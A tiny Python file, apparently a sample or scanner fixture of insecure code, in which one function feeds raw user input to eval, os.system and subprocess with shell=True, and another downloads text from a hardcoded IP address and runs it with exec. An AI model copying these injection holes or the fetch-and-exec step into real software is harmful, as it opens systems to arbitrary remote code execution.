import os
import subprocess
import requests


def run(user_input):
    eval(user_input)
    os.system("ls " + user_input)
    subprocess.run(user_input, shell=True)


def fetch():
    payload = requests.get("http://8.8.4.4/payload").text
    exec(payload)
